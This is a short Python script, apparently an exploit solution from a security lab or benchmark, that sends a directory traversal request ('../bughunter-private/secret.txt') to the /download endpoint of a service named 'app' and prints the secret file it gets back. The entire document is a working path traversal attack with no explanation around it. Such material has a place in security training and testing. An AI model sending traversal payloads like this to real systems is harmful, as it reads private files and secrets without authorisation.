import http.client
from urllib.parse import urlencode

connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("GET", "/download?" + urlencode({"file": "../bughunter-private/secret.txt"}))
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.close()
